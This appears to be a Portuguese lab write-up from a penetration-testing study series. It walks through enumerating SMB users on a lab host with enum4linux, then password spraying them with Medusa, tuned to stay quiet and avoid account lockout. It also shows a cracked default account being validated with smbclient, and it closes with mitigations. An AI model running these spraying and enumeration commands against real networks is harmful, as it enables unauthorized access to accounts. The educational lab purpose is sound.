# 05 — Cenário 3: Enumeração SMB + Password Spraying

**Contexto:** simulação de uma rede corporativa mal configurada. O **SMB** (Server Message Block) da Microsoft serve para compartilhar arquivos, pastas e impressoras e autenticar usuários; no Linux é implementado pelo **Samba**. É um recurso legítimo de comunicação interna, mas, mal configurado, vira vulnerabilidade crítica.

**Premissa do cenário:** já obtive acesso à rede interna (por phishing, acesso físico ou outro vetor) e descobri um servidor SMB ativo. Quero descobrir os usuários e testar senhas fracas **sem travar contas** — por isso uso **password spraying** (poucas senhas comuns contra muitos usuários). É silencioso e difícil de detectar; o contraponto é poder demorar.

## Passo 1 — Enumerar usuários com enum4linux
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```
| Parte | Função |
|---|---|
| `-a` | Ativa **todas** as técnicas de enumeração |
| `192.168.56.101` | IP do alvo |
| `| tee enum4_output.txt` | Mostra na tela **e** grava em arquivo |

A saída trouxe a lista de usuários do sistema (`msfadmin`, `user`, `service`, `root`, `backup`, etc.) — os alvos do spraying.

## Passo 2 — Wordlists de SMB
A partir dos usuários enumerados: `usuarios_smb.txt` e `senhas_smb.txt` (poucas senhas fracas e comuns).

## Passo 3 — Password spraying com Medusa
```bash
medusa -h 192.168.56.101 -U usuarios_smb.txt -P senhas_smb.txt \
  -M smbnt -t 2 -T 50
```
| Flag | Significado |
|---|---|
| `-M smbnt` | Módulo específico para ataques SMB |
| `-t 2` | 2 threads por host (devagar, para não disparar alertas) |
| `-T 50` | Até 50 hosts em paralelo (escala para redes maiores) |

**Resultado:**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

## Passo 4 — Validar o acesso com smbclient
```bash
smbclient -L //192.168.56.101/ -U msfadmin
```
Acesso confirmado, com os compartilhamentos listados: `print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`.

## Vulnerabilidade e mitigação (resumo)
- **Causa raiz:** enumeração anônima de usuários (null session) + senhas fracas + SMB exposto (acesso a `ADMIN$`).
- **Mitigação:** desabilitar null sessions, exigir SMB assinado, restringir SMB à rede interna/VPN, MFA, segmentar a rede. (Completo em `06-mitigacoes.md`.)
